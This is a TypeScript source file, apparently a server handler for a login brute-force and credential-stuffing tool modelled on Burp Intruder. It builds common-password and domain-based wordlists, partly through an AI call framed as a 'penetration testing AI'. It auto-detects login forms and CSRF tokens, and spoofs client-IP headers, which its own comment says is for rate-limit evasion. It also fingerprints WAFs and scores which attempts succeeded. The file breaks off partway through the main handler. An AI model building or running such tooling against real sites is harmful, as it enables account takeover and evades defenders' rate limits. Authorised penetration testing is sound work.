import { createHash } from 'crypto';
import * as http from 'http';
import * as https from 'https';

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, content-type',
};

// ──────────────────────────────────────────
// TYPES
// ──────────────────────────────────────────
interface IntruderResult {
    payload: string;
    payload2?: string;
    processedPayload: string;
    statusCode: number;
    contentLength: number;
    responseTime: number;
    redirectUrl?: string;
    match: boolean;
    confidence: number; // 0-100 confidence score
    confidenceLevel: 'HIGH' | 'MEDIUM' | 'LOW' | 'NONE';
    matchReason: string;
    matchSignals: string[];
    responseSnippet: string;
    responseTitle?: string;
    isRateLimited: boolean;
    isWafBlocked: boolean;
    wafName?: string;
    grepExtracts?: Record<string, string>;
    setCookies?: string[];
}

interface IntruderStats {
    totalTested: number;
    matchCount: number;
    highConfidenceCount: number;
    mediumConfidenceCount: number;
    rateLimitedCount: number;
    wafBlockedCount: number;
    baseline: {
        status: number;
        contentLength: number;
        contentLengthStdDev: number;
        bodyHash: string;
        title: string;
    };
    formDetected: boolean;
    formInfo?: {
        action: string;
        method: string;
        usernameField: string;
        passwordField: string;
        hasCsrf: boolean;
    };
    wordlistSize: number;
    attackMode: string;
    avgResponseTime: number;
    adaptiveThrottleActivated: boolean;
}

// ──────────────────────────────────────────
// PAYLOAD PROCESSING RULES (Burp-level)
// ──────────────────────────────────────────
type PayloadRule = 'none' | 'url-encode' | 'double-url-encode' | 'base64' | 'md5' | 'sha1' | 'sha256'
    | 'uppercase' | 'lowercase' | 'reverse' | 'html-encode' | 'unicode-escape' | 'case-substitution';

function applyPayloadRules(payload: string, rules: PayloadRule[], prefix = '', suffix = ''): string {
    let result = payload;
    for (const rule of rules) {
        switch (rule) {
            case 'url-encode': result = encodeURIComponent(result); break;
            case 'double-url-encode': result = encodeURIComponent(encodeURIComponent(result)); break;
            case 'base64': result = Buffer.from(result).toString('base64'); break;
            case 'md5': result = createHash('md5').update(result).digest('hex'); break;
            case 'sha1': result = createHash('sha1').update(result).digest('hex'); break;
            case 'sha256': result = createHash('sha256').update(result).digest('hex'); break;
            case 'uppercase': result = result.toUpperCase(); break;
            case 'lowercase': result = result.toLowerCase(); break;
            case 'reverse': result = result.split('').reverse().join(''); break;
            case 'html-encode': result = result.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;'); break;
            case 'unicode-escape': result = Array.from(result).map(c => `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`).join(''); break;
            case 'case-substitution': result = result.replace(/a/gi, '@').replace(/s/gi, '$').replace(/o/gi, '0').replace(/i/gi, '1').replace(/e/gi, '3'); break;
            case 'none': break;
        }
    }
    return `${prefix}${result}${suffix}`;
}

// ──────────────────────────────────────────
// AI WORDLIST GENERATION
// ──────────────────────────────────────────
import { callAI } from '../ai-provider.js';

async function generateSmartWordlist(target: string, username: string, mode: 'passwords' | 'usernames', aiPrompt?: string): Promise<string[]> {
    const domain = target.split('.')[0];
    const year = new Date().getFullYear();

    if (aiPrompt) {
        try {
            const result = await callAI({
                purpose: 'Login Intruder Wordlist Gen',
                messages: [
                    {
                        role: 'system',
                        content: `You are an expert penetration testing AI. Generate a maximum of 50 ${mode} for brute-forcing against ${target}. 
The user provided the following instructions/context: "${aiPrompt}". 
Return ONLY a raw list of passwords/usernames separated by newlines, with no markdown, no quotes, no numbers formatting, and no extra text.`
                    }
                ]
            });

            if (result.success && result.content) {
                const aiList = result.content.split('\n').map(line => line.trim()).filter(Boolean);
                if (aiList.length > 0) return aiList;
            }
        } catch (aiError) {
            console.warn('[Intruder] AI wordlist generation failed, using static list:', aiError instanceof Error ? aiError.message : 'unknown');
            // Fall through to static wordlist
        }
    }


    if (mode === 'usernames') {
        return [
            'admin', 'administrator', 'root', 'user', 'test', 'guest', 'info', 'adm',
            'webmaster', 'manager', 'support', 'operator', 'superadmin', 'sysadmin',
            'admin1', 'admin123', 'adminadmin', 'demo', 'master', 'backup',
            'service', 'system', 'staff', 'moderator', 'editor', 'owner',
            // Target-based
            domain, `admin@${target}`, `info@${target}`, `root@${target}`,
        ].filter(Boolean);
    }

    // Password list — context-aware
    const years = [year, year - 1, year - 2];

    const base = [
        // Most common passwords (RockYou + SecLists top)
        'password', '123456', '12345678', '123456789', '1234567890',
        'admin', 'admin123', 'admin1234', 'password1', 'password123',
        'letmein', 'welcome', 'monkey', 'dragon', 'master',
        'qwerty', 'abc123', 'login', 'princess', 'passw0rd',
        '111111', '123123', 'shadow', 'sunshine', 'trust',
        'iloveyou', 'batman', 'access', 'hello', 'charlie',
        'donald', 'test', 'test123', 'root', 'toor',
        'P@ssw0rd', 'P@ssword1', 'Pa$$w0rd', 'Passw0rd!',
        'Welcome1', 'Welcome123', 'Admin123!', 'Admin@123',
        'changeme', 'changeme1', 'default', 'secret',
        'guest', 'guest123', 'temp', 'temp123',
        'pass', 'pass123', 'pass1234', 'passwd',
        // Industry-level common combinations
        'qwe123', 'asd123', 'zxc123', 'wsx123', 'Admin12345',
        'Password123!', 'Welcome@123', 'Spring2023', 'Fall2023',
        'Summer2023', 'Winter2023', 'Spring2024', 'Fall2024',
    ];

    // Year-based
    for (const y of years) {
        base.push(
            `${domain}${y}`, `${domain}@${y}`, `${domain}${y}!`,
            `admin${y}`, `password${y}`, `P@ssw0rd${y}`,
            `${y}`, `${y}!`, `${y}#`,
            `${domain}!${y}`, `Welcome${y}`, `Spring${y}`, `Fall${y}`, `Winter${y}`, `Summer${y}`
        );
    }

    // Username-based derivations
    if (username) {
        base.push(
            username, `${username}123`, `${username}1234`, `${username}!`,
            `${username}@123`, `${username}${year}`, `${username}@${year}`,
            `${username}1`, `${username}12`,
        );
    }

    // Domain-specific
    base.push(
        domain, `${domain}123`, `${domain}1234`, `${domain}!`,
        `${domain}@123`, `${domain}#1`, `${domain}admin`,
        `${domain.charAt(0).toUpperCase() + domain.slice(1)}123!`,
        `${domain.charAt(0).toUpperCase() + domain.slice(1)}!`,
    );

    return [...new Set(base)];
}

// ──────────────────────────────────────────
// RAW HTTP CLIENT (Native http/https — no fetch)
// Full control over redirects, cookies, status codes
// ──────────────────────────────────────────
interface RawResponse {
    status: number;
    headers: Record<string, string | string[]>;
    body: string;
    location?: string;
    setCookies: string[];
    responseTime: number;
}

const USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
];

function randomUA(): string {
    return USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];
}

function spoofIP(): string {
    return `${Math.floor(Math.random() * 224) + 1}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 254) + 1}`;
}

async function rawRequest(
    urlStr: string,
    opts: {
        method?: string;
        headers?: Record<string, string>;
        body?: string;
        cookies?: string;
        timeoutMs?: number;
        followRedirects?: boolean;
        maxRedirects?: number;
    } = {}
): Promise<RawResponse | null> {
    const method = opts.method || 'GET';
    const timeoutMs = opts.timeoutMs || 15000;
    const followRedirects = opts.followRedirects ?? false;
    const maxRedirects = opts.maxRedirects || 5;

    let currentUrl = urlStr;
    let redirectCount = 0;
    let allSetCookies: string[] = [];

    while (true) {
        const result = await _singleRequest(currentUrl, method, opts.headers || {}, opts.body, opts.cookies, timeoutMs);
        if (!result) return null;

        // Collect cookies from every hop
        allSetCookies = allSetCookies.concat(result.setCookies);

        // Handle redirects manually
        if (followRedirects && [301, 302, 303, 307, 308].includes(result.status) && result.location) {
            redirectCount++;
            if (redirectCount > maxRedirects) break;

            // Resolve relative redirect URLs
            try {
                const base = new URL(currentUrl);
                currentUrl = new URL(result.location, base).href;
            } catch {
                break;
            }
            continue;
        }

        result.setCookies = allSetCookies;
        return result;
    }

    return null;
}

function _singleRequest(
    urlStr: string,
    method: string,
    headers: Record<string, string>,
    body: string | undefined,
    cookies: string | undefined,
    timeoutMs: number
): Promise<RawResponse | null> {
    return new Promise((resolve) => {
        const start = Date.now();
        let isDone = false;

        const done = (result: RawResponse | null) => {
            if (isDone) return;
            isDone = true;
            resolve(result);
        };

        try {
            const parsed = new URL(urlStr);
            const isHttps = parsed.protocol === 'https:';
            const lib = isHttps ? https : http;

            const reqHeaders: Record<string, string> = {
                'User-Agent': randomUA(),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.9',
                'Accept-Encoding': 'identity',
                'Connection': 'close',
                ...headers,
            };

            // IP spoofing headers for rate-limit evasion
            const fakeIP = spoofIP();
            reqHeaders['X-Forwarded-For'] = fakeIP;
            reqHeaders['X-Real-IP'] = fakeIP;
            reqHeaders['True-Client-IP'] = fakeIP;

            if (cookies) {
                reqHeaders['Cookie'] = cookies;
            }

            if (body) {
                reqHeaders['Content-Length'] = Buffer.byteLength(body).toString();
            }

            const options: any = {
                hostname: parsed.hostname,
                port: parsed.port || (isHttps ? 443 : 80),
                path: parsed.pathname + parsed.search,
                method,
                headers: reqHeaders,
                rejectUnauthorized: false,
                timeout: timeoutMs,
            };

            const req = lib.request(options, (res: http.IncomingMessage) => {
                const chunks: Buffer[] = [];
                let totalLen = 0;
                res.on('data', (chunk: Buffer) => {
                    chunks.push(chunk);
                    totalLen += chunk.length;
                    if (totalLen > 2 * 1024 * 1024) res.destroy(); // 2MB limit
                });
                res.on('end', () => {
                    const bodyText = Buffer.concat(chunks).toString('utf8');

                    // Extract Set-Cookie headers
                    const rawCookies = res.headers['set-cookie'] || [];
                    const setCookies = Array.isArray(rawCookies) ? rawCookies : [rawCookies];

                    // Extract location header
                    const location = res.headers.location as string | undefined;

                    done({
                        status: res.statusCode || 500,
                        headers: res.headers as Record<string, string | string[]>,
                        body: bodyText,
                        location,
                        setCookies,
                        responseTime: Date.now() - start,
                    });
                });
                res.on('error', () => done(null));
            });

            const timer = setTimeout(() => {
                req.destroy();
                done(null);
            }, timeoutMs);

            req.on('error', () => {
                clearTimeout(timer);
                done(null);
            });
            req.on('close', () => clearTimeout(timer));

            if (body) {
                req.write(body);
            }
            req.end();
        } catch (e) {
            done(null);
        }
    });
}

// ──────────────────────────────────────────
// COOKIE JAR
// ──────────────────────────────────────────
class CookieJar {
    private cookies: Map<string, string> = new Map();

    update(setCookieHeaders: string[]): void {
        for (const header of setCookieHeaders) {
            const parts = header.split(';')[0]; // Get name=value part
            const eqIdx = parts.indexOf('=');
            if (eqIdx > 0) {
                const name = parts.substring(0, eqIdx).trim();
                const value = parts.substring(eqIdx + 1).trim();
                this.cookies.set(name, value);
            }
        }
    }

    toString(): string {
        return Array.from(this.cookies.entries())
            .map(([name, value]) => `${name}=${value}`)
            .join('; ');
    }

    isEmpty(): boolean {
        return this.cookies.size === 0;
    }
}

// ──────────────────────────────────────────
// FORM DETECTION
// ──────────────────────────────────────────
interface FormInfo {
    action: string;
    method: string;
    usernameField: string;
    passwordField: string;
    csrfField?: string;
    csrfValue?: string;
    extraFields: Record<string, string>;
    isJsonEndpoint: boolean;
}

function detectLoginForm(html: string, baseUrl: string): FormInfo | null {
    // Find password field name
    const pwdMatch = html.match(/name=["']([^"']*(?:pass|pwd|password|senha|contraseña)[^"']*)["']/i);
    const passwordField = pwdMatch?.[1] || 'password';

    // Find username field
    const userPatterns = [
        /name=["']([^"']*(?:user|login|email|account|name|username|uname|usr)[^"']*)["']/i,
        /name=["'](j_username|log|user_login|identity|credential)["']/i,
    ];
    let usernameField = 'username';
    for (const pat of userPatterns) {
        const m = html.match(pat);
        if (m) { usernameField = m[1]; break; }
    }

    // Find form action
    const formMatch = html.match(/<form[^>]*action=["']([^"']*)["'][^>]*>/i);
    let action = formMatch?.[1] || '';
    if (action && !action.startsWith('http')) {
        action = action.startsWith('/') ? `${baseUrl}${action}` : `${baseUrl}/${action}`;
    }
    if (!action) action = baseUrl;

    // Find form method
    const methodMatch = html.match(/<form[^>]*method=["']([^"']*)["']/i);
    const method = methodMatch?.[1]?.toUpperCase() || 'POST';

    // CSRF token
    let csrfField: string | undefined;
    let csrfValue: string | undefined;
    const csrfPatterns = [
        /name=["'](csrf[_-]?token|_token|csrfmiddlewaretoken|authenticity_token|__RequestVerificationToken|_csrf|security_token)["'][^>]*value=["']([^"']*)["']/i,
        /value=["']([^"']*)["'][^>]*name=["'](csrf[_-]?token|_token|csrfmiddlewaretoken|authenticity_token)["']/i,
    ];
    for (const pat of csrfPatterns) {
        const m = html.match(pat);
        if (m) {
            if (m[1].length < m[2].length) {
                csrfField = m[1]; csrfValue = m[2];
            } else {
                csrfField = m[2]; csrfValue = m[1];
            }
            break;
        }
    }

    // Extra hidden fields
    const extraFields: Record<string, string> = {};
    const hiddenRegex = /<input[^>]*type=["']hidden["'][^>]*name=["']([^"']*)["'][^>]*value=["']([^"']*)["'][^>]*>/gi;
    let hm;
    while ((hm = hiddenRegex.exec(html)) !== null) {
        if (hm[1] !== csrfField && hm[1] !== passwordField && hm[1] !== usernameField) {
            extraFields[hm[1]] = hm[2];
        }
    }

    // Detect JSON endpoint
    const isJsonEndpoint = action.includes('/api/') || action.includes('graphql') || action.includes('.json')
        || html.includes('application/json') || html.includes('fetch(') || html.includes('axios');

    return { action, method, usernameField, passwordField, csrfField, csrfValue, extraFields, isJsonEndpoint };
}

// ──────────────────────────────────────────
// WAF DETECTION
// ──────────────────────────────────────────
const WAF_FINGERPRINTS = [
    { name: 'Cloudflare', body: ['cloudflare', 'cf-ray', 'checking your browser'], header: ['cf-ray'] },
    { name: 'Akamai', body: ['akamai', 'access denied', 'reference #'], header: ['x-akamai-request-id'] },
    { name: 'Imperva', body: ['incapsula', 'imperva', 'incident id'], header: ['x-iinfo'] },
    { name: 'AWS WAF', body: ['awswaf', 'request blocked'], header: ['x-amzn-requestid'] },
    { name: 'F5 BIG-IP', body: ['the requested url was rejected', 'request rejected'], header: ['x-wa-info'] },
    { name: 'ModSecurity', body: ['mod_security', 'not acceptable', 'security violation'], header: [] },
    { name: 'Wordfence', body: ['wordfence', 'a potentially unsafe operation'], header: [] },
    { name: 'Sucuri', body: ['sucuri', 'access denied - sucuri'], header: ['x-sucuri-id'] },
    { name: 'DDoS-Guard', body: ['ddos-guard', 'please wait while'], header: [] },
    { name: 'Barracuda', body: ['barracuda', 'web application firewall'], header: [] },
];

function detectWaf(body: string, headers: Record<string, string | string[]>, status: number): { isWaf: boolean; name: string } {
    const lowerBody = body.toLowerCase();
    for (const waf of WAF_FINGERPRINTS) {
        const bodyMatch = waf.body.some(p => lowerBody.includes(p));
        const headerMatch = waf.header.some(h => headers[h] !== undefined);
        if (bodyMatch || headerMatch) return { isWaf: true, name: waf.name };
    }
    // Generic WAF detection
    if ((status === 403 || status === 429 || status === 406) &&
        (lowerBody.includes('blocked') || lowerBody.includes('denied') || lowerBody.includes('security'))) {
        return { isWaf: true, name: 'Generic WAF' };
    }
    return { isWaf: false, name: '' };
}

// ──────────────────────────────────────────
// ADVANCED BODY FINGERPRINTING
// ──────────────────────────────────────────

/** Extract the HTML tag skeleton (strip all text content, keep structure) */
function structuralHash(html: string): string {
    // Extract tag tree: <div><form><input></form></div> etc
    const tags = html.match(/<\/?[a-zA-Z][a-zA-Z0-9]*[^>]*>/g) || [];
    const skeleton = tags.map(t => {
        const match = t.match(/^<\/?([a-zA-Z][a-zA-Z0-9]*)/);
        return match ? (t.startsWith('</') ? `</${match[1]}>` : `<${match[1]}>`) : '';
    }).join('');
    return createHash('md5').update(skeleton).digest('hex').substring(0, 16);
}

/** Extract page title */
function extractTitle(html: string): string {
    const match = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    return match ? match[1].trim() : '';
}

/** Compute stable content hash — strips only truly dynamic tokens (CSRF, nonces, timestamps) */
function stableBodyHash(html: string): string {
    let cleaned = html;
    // Strip CSRF tokens (32-64 char hex/base64 strings in hidden inputs)
    cleaned = cleaned.replace(/value=["'][a-zA-Z0-9+/=]{32,64}["']/g, 'value="STRIPPED"');
    // Strip inline nonces
    cleaned = cleaned.replace(/nonce=["'][^"']*["']/g, 'nonce="STRIPPED"');
    // Strip Unix timestamps (10-13 digits)
    cleaned = cleaned.replace(/\b\d{10,13}\b/g, 'TS');
    // Normalize whitespace
    cleaned = cleaned.replace(/\s+/g, ' ');
    return createHash('md5').update(cleaned).digest('hex').substring(0, 16);
}

/** N-gram character similarity score (0-100) between two strings */
function ngramSimilarity(a: string, b: string, n: number = 3): number {
    if (!a || !b) return 0;
    const sA = a.substring(0, 5000).toLowerCase().replace(/\s+/g, ' ');
    const sB = b.substring(0, 5000).toLowerCase().replace(/\s+/g, ' ');

    const gramsA = new Set<string>();
    const gramsB = new Set<string>();

    for (let i = 0; i <= sA.length - n; i++) gramsA.add(sA.substring(i, i + n));
    for (let i = 0; i <= sB.length - n; i++) gramsB.add(sB.substring(i, i + n));

    if (gramsA.size === 0 || gramsB.size === 0) return 0;

    let intersection = 0;
    for (const gram of gramsA) {
        if (gramsB.has(gram)) intersection++;
    }

    const union = gramsA.size + gramsB.size - intersection;
    return Math.round((intersection / union) * 100);
}

/** Detect key elements in response that indicate auth state */
function detectAuthElements(html: string): { hasLogout: boolean; hasDashboard: boolean; hasErrorDiv: boolean; hasLoginForm: boolean } {
    const lower = html.toLowerCase();
    return {
        hasLogout: /logout|sign.?out|log.?out/i.test(lower),
        hasDashboard: /dashboard|control.?panel|admin.?panel|my.?account|profile|welcome/i.test(lower),
        hasErrorDiv: /class=["'][^"']*error[^"']*["']|class=["'][^"']*alert[^"']*["']|class=["'][^"']*warning[^"']*["']/i.test(lower),
        hasLoginForm: /type=["']password["']/i.test(lower),
    };
}

// ──────────────────────────────────────────
// MULTI-BASELINE STATISTICAL FINGERPRINTING
// ──────────────────────────────────────────
interface BaselineProfile {
    statusCode: number;
    contentLengths: number[];
    medianLength: number;
    stdDevLength: number;
    bodyHashes: string[];
    structuralHashes: string[];
    title: string;
    authElements: ReturnType<typeof detectAuthElements>;
    bodies: string[];
    redirectUrl?: string;
}

function computeMedian(nums: number[]): number {
    const sorted = [...nums].sort((a, b) => a - b);
    const mid = Math.floor(sorted.length / 2);
    return sorted.length % 2 !== 0 ? sorted[mid] : (sorted[mid - 1] + sorted[mid]) / 2;
}

function computeStdDev(nums: number[]): number {
    if (nums.length < 2) return 0;
    const mean = nums.reduce((a, b) => a + b, 0) / nums.length;
    const variance = nums.reduce((sum, val) => sum + Math.pow(val - mean, 2), 0) / nums.length;
    return Math.sqrt(variance);
}

// ──────────────────────────────────────────
// ADVANCED MATCH ENGINE — Confidence Scoring
// ──────────────────────────────────────────
function computeConfidence(
    res: { status: number; body: string; responseTime: number; location?: string },
    baseline: BaselineProfile,
    successIndicators: string[],
    failureIndicators: string[],
    avgBaselineTime: number,
    responseTimeThreshold: number,
    customMatchRe: RegExp | null,
    customNegativeRe: RegExp | null,
    grepPatterns: Record<string, string>,
): { confidence: number; level: 'HIGH' | 'MEDIUM' | 'LOW' | 'NONE'; signals: string[]; isRateLimited: boolean; isWafBlocked: boolean; wafName: string; grepExtracts: Record<string, string> } {
    const lower = res.body.toLowerCase();
    const signals: string[] = [];
    let score = 0;

    // ── WAF / RATE LIMIT DETECTION ──
    const waf = detectWaf(res.body, {}, res.status);
    const isRateLimited = res.status === 429;
    const isWafBlocked = waf.isWaf && [403, 406, 503].includes(res.status) && res.status !== baseline.statusCode;

    if (isRateLimited || isWafBlocked) {
        return {
            confidence: 0,
            level: 'NONE',
            signals: [isRateLimited ? `Rate-limited (HTTP 429)` : `WAF blocked by ${waf.name} (HTTP ${res.status})`],
            isRateLimited,
            isWafBlocked,
            wafName: waf.name,
            grepExtracts: {},
        };
    }

    // ── EXPLICIT FAILURE INDICATORS — check first ──
    for (const indicator of failureIndicators) {
        if (lower.includes(indicator.toLowerCase())) {
            signals.push(`Failure indicator found: "${indicator}"`);
            score -= 30; // Strong negative signal
        }
    }

    // ── SIGNAL 1: Status Code Divergence (max +25) ──
    if (res.status !== baseline.statusCode) {
        if ([301, 302, 303, 307, 308].includes(res.status)) {
            // Redirect — check where it goes
            if (res.location) {
                const locLower = (res.location || '').toLowerCase();
                if (locLower.includes('login') || locLower.includes('signin') || locLower.includes('error') || locLower.includes('denied')) {
                    signals.push(`Redirect back to auth: ${res.location}`);
                    score -= 10;
                } else {
                    signals.push(`Auth redirect to: ${res.location} (was ${baseline.statusCode})`);
                    score += 25;
                }
            } else {
                signals.push(`Status changed: ${baseline.statusCode} → ${res.status}`);
                score += 15;
            }
        } else if (res.status === 200 && baseline.statusCode !== 200) {
            signals.push(`Status 200 (baseline was ${baseline.statusCode})`);
            score += 25;
        } else {
            signals.push(`Status diverged: ${baseline.statusCode} → ${res.status}`);
            score += 10;
        }
    }

    // ── SIGNAL 2: Content-Length Statistical Deviation (max +20) ──
    const lenDiff = Math.abs(res.body.length - baseline.medianLength);
    const threshold = Math.max(baseline.stdDevLength * 2, baseline.medianLength * 0.03); // 2σ or 3%, whichever is larger
    if (lenDiff > threshold && threshold > 0) {
        const sigma = baseline.stdDevLength > 0 ? (lenDiff / baseline.stdDevLength).toFixed(1) : 'inf';
        signals.push(`Length deviation: ${res.body.length} vs median ${baseline.medianLength} (${sigma}σ)`);
        score += Math.min(20, Math.round((lenDiff / baseline.medianLength) * 100));
    }

    // ── SIGNAL 3: Structural Hash Change (max +20) ──
    const resStructHash = structuralHash(res.body);
    const structuralMatch = baseline.structuralHashes.includes(resStructHash);
    if (!structuralMatch) {
        signals.push(`HTML structure changed (hash: ${resStructHash})`);
        score += 20;
    }

    // ── SIGNAL 4: Body Content Hash Change ──
    const resBodyHash = stableBodyHash(res.body);
    const bodyHashMatch = baseline.bodyHashes.includes(resBodyHash);
    if (!bodyHashMatch && structuralMatch) {
        // Structure same but content different — moderate signal
        signals.push(`Content hash changed: ${resBodyHash}`);
        score += 8;
    }

    // ── SIGNAL 5: Success Keyword Detection (max +15) ──
    for (const indicator of successIndicators) {
        if (lower.includes(indicator.toLowerCase())) {
            signals.push(`Success indicator: "${indicator}"`);
            score += 15;
            break; // Only count once
        }
    }

    // ── SIGNAL 6: Auth Element Analysis (max +10) ──
    const resElements = detectAuthElements(res.body);
    if (resElements.hasLogout && !baseline.authElements.hasLogout) {
        signals.push('Logout button appeared');
        score += 10;
    }
    if (resElements.hasDashboard && !baseline.authElements.hasDashboard) {
        signals.push('Dashboard content appeared');
        score += 10;
    }
    if (!resElements.hasLoginForm && baseline.authElements.hasLoginForm) {
        signals.push('Login form disappeared');
        score += 8;
    }
    if (resElements.hasErrorDiv && baseline.authElements.hasErrorDiv) {
        // Both have error — probably still the same login page
        score -= 5;
    }

    // ── SIGNAL 7: Title Change (max +5) ──
    const resTitle = extractTitle(res.body);
    if (resTitle && baseline.title && resTitle !== baseline.title) {
        signals.push(`Page title changed: "${baseline.title}" → "${resTitle}"`);
        score += 5;
    }

    // ── SIGNAL 8: Response Time Anomaly (max +5) ──
    if (responseTimeThreshold > 0 && res.responseTime > responseTimeThreshold) {
        signals.push(`Response time anomaly: ${res.responseTime}ms (threshold: ${responseTimeThreshold}ms)`);
        score += 5;
    } else if (avgBaselineTime > 0 && res.responseTime > avgBaselineTime * 3) {
        signals.push(`Response 3x slower: ${res.responseTime}ms vs avg ${avgBaselineTime}ms`);
        score += 3;
    }

    // ── SIGNAL 9: N-gram Similarity (penalty for high similarity to baseline) ──
    if (baseline.bodies.length > 0) {
        const similarities = baseline.bodies.map(b => ngramSimilarity(res.body, b));
        const maxSimilarity = Math.max(...similarities);
        if (maxSimilarity > 95) {
            // Very similar to baseline — strongly suggests NOT a match
            signals.push(`Response nearly identical to baseline (${maxSimilarity}% similar)`);
            score -= 15;
        } else if (maxSimilarity < 50 && res.body.length > 100) {
            // Very different from baseline — good signal
            signals.push(`Response substantially different from baseline (${maxSimilarity}% similar)`);
            score += 5;
        }
    }

    // ── SIGNAL 10: Custom Regex Match ──
    if (customMatchRe && customMatchRe.test(res.body)) {
        signals.push(`Custom regex matched`);
        score += 20;
    }
    if (customNegativeRe && customNegativeRe.test(res.body)) {
        signals.push(`Negative regex matched — forced non-match`);
        score -= 40;
    }

    // ── GREP-EXTRACT ──
    const grepExtracts: Record<string, string> = {};
    for (const [name, pattern] of Object.entries(grepPatterns)) {
        try {
            const re = new RegExp(pattern, 'i');
            const match = res.body.match(re);
            if (match) {
                grepExtracts[name] = match[1] || match[0];
            }
        } catch { /* skip invalid regex */ }
    }

    // Clamp score to 0-100
    const finalScore = Math.max(0, Math.min(100, score));

    const level: 'HIGH' | 'MEDIUM' | 'LOW' | 'NONE' = finalScore >= 80 ? 'HIGH' :
        finalScore >= 50 ? 'MEDIUM' :
            finalScore >= 15 ? 'LOW' : 'NONE';

    return {
        confidence: finalScore,
        level,
        signals,
        isRateLimited: false,
        isWafBlocked: false,
        wafName: '',
        grepExtracts,
    };
}

// ──────────────────────────────────────────
// ATTACK MODE GENERATORS
// ──────────────────────────────────────────
type AttackMode = 'sniper' | 'pitchfork' | 'cluster-bomb' | 'credential-stuffing';

interface AttackPayload {
    username: string;
    password: string;
    rawPayload: string;
    rawPayload2?: string;
}

function generateAttackPayloads(
    mode: AttackMode,
    payloadMode: 'passwords' | 'usernames',
    wordlist: string[],
    wordlist2: string[],
    staticUsername: string,
    staticPassword: string,
    comboList: string[],
): AttackPayload[] {
    const payloads: AttackPayload[] = [];

    switch (mode) {
        case 'sniper':
            // Single payload list into single position
            for (const payload of wordlist) {
                payloads.push({
                    username: payloadMode === 'usernames' ? payload : staticUsername,
                    password: payloadMode === 'passwords' ? payload : staticPassword,
                    rawPayload: payload,
                });
            }
            break;

        case 'pitchfork':
            // Two parallel lists — zip them together
            {
                const len = Math.min(wordlist.length, wordlist2.length);
                for (let i = 0; i < len; i++) {
                    payloads.push({
                        username: wordlist[i],
                        password: wordlist2[i],
                        rawPayload: wordlist[i],
                        rawPayload2: wordlist2[i],
                    });
                }
            }
            break;

        case 'cluster-bomb':
            // All combinations username × password
            for (const user of wordlist) {
                for (const pass of wordlist2) {
                    payloads.push({
                        username: user,
                        password: pass,
                        rawPayload: user,
                        rawPayload2: pass,
                    });
                }
            }
            break;

        case 'credential-stuffing':
            // Combo list: user:pass format
            for (const combo of comboList) {
                const sepIdx = combo.indexOf(':');
                if (sepIdx > 0) {
                    const user = combo.substring(0, sepIdx);
                    const pass = combo.substring(sepIdx + 1);
                    payloads.push({
                        username: user,
                        password: pass,
                        rawPayload: combo,
                    });
                }
            }
            break;
    }

    return payloads;
}

// ──────────────────────────────────────────
// MAIN HANDLER
// ──────────────────────────────────────────
export const handler = async (req: Request): Promise<Response> => {
    if (req.method === 'OPTIONS') {
        return new Response(null, { headers: corsHeaders });
    }
    try {
        const body = await req.json();
        const {
            targetUrl,
            username = '',
            password = 'password',
            usernameField,
            passwordField,
            method = 'POST',
            payloads,
            payloads2 = [],
            payloadMode = 'passwords',
            comboList = [],
            attackMode = 'sniper' as AttackMode,
            csrfField,
            csrfValue,
            extraFields = {},
            autoDetect = true,
            aiPrompt = '',
            successIndicators = ['dashboard', 'welcome', 'logout', 'my account', 'profile', 'signed in', 'logged in'],
            failureIndicators = ['invalid', 'incorrect', 'wrong', 'failed', 'error', 'denied', 'try again', 'bad credentials', 'unauthorized', 'authentication failed'],
            // Payload processing
            payloadRules = ['none'] as PayloadRule[],
            payloadPrefix = '',
            payloadSuffix = '',
            // Throttle controls
            delayMs = 200,
            concurrency = 3,
            adaptiveThrottle = true,
            // CSRF refresh per request
            refreshCsrf = false,
            // Match rules
            matchRegex = '',
            negativeMatchRegex = '',
            responseTimeThreshold = 0,
            // Grep-extract patterns
            grepPatterns = {} as Record<string, string>,
            // Custom headers
            customHeaders = {} as Record<string, string>,
            // Content type
            contentType = 'auto',
        } = body;

        if (!targetUrl) {
            return new Response(
                JSON.stringify({ error: 'targetUrl is required' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
            );
        }

        // Validate URL format
        let target: URL;
        try {
            // Auto-prepend https:// if no protocol
            const urlStr = targetUrl.match(/^https?:\/\//) ? targetUrl : `https://${targetUrl}`;
            target = new URL(urlStr);
        } catch {
            return new Response(
                JSON.stringify({ error: `Invalid target URL: "${targetUrl}". Please provide a valid URL like https://example.com/login` }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
            );
        }
        
        const resolvedTargetUrl = target.href;
        console.log(`[Intruder] Starting attack on ${resolvedTargetUrl} | user: ${username} | mode: ${payloadMode} | attackMode: ${attackMode}`);

        // ────────────────────────────────────────
        // STEP 1: Fetch login page + form detection
        // ────────────────────────────────────────
        let formInfo: FormInfo | null = null;
        const cookieJar = new CookieJar();

        if (autoDetect) {
            try {
                const pageResp = await rawRequest(resolvedTargetUrl, { followRedirects: true, maxRedirects: 3 });
                if (pageResp) {
                    cookieJar.update(pageResp.setCookies);
                    formInfo = detectLoginForm(pageResp.body, target.origin);
                    console.log(`[Intruder] Detected form: action=${formInfo?.action} user=${formInfo?.usernameField} pass=${formInfo?.passwordField} csrf=${formInfo?.csrfField}`);
                }
            } catch (e) {
                console.log(`[Intruder] Form detection failed: ${e}`);
            }
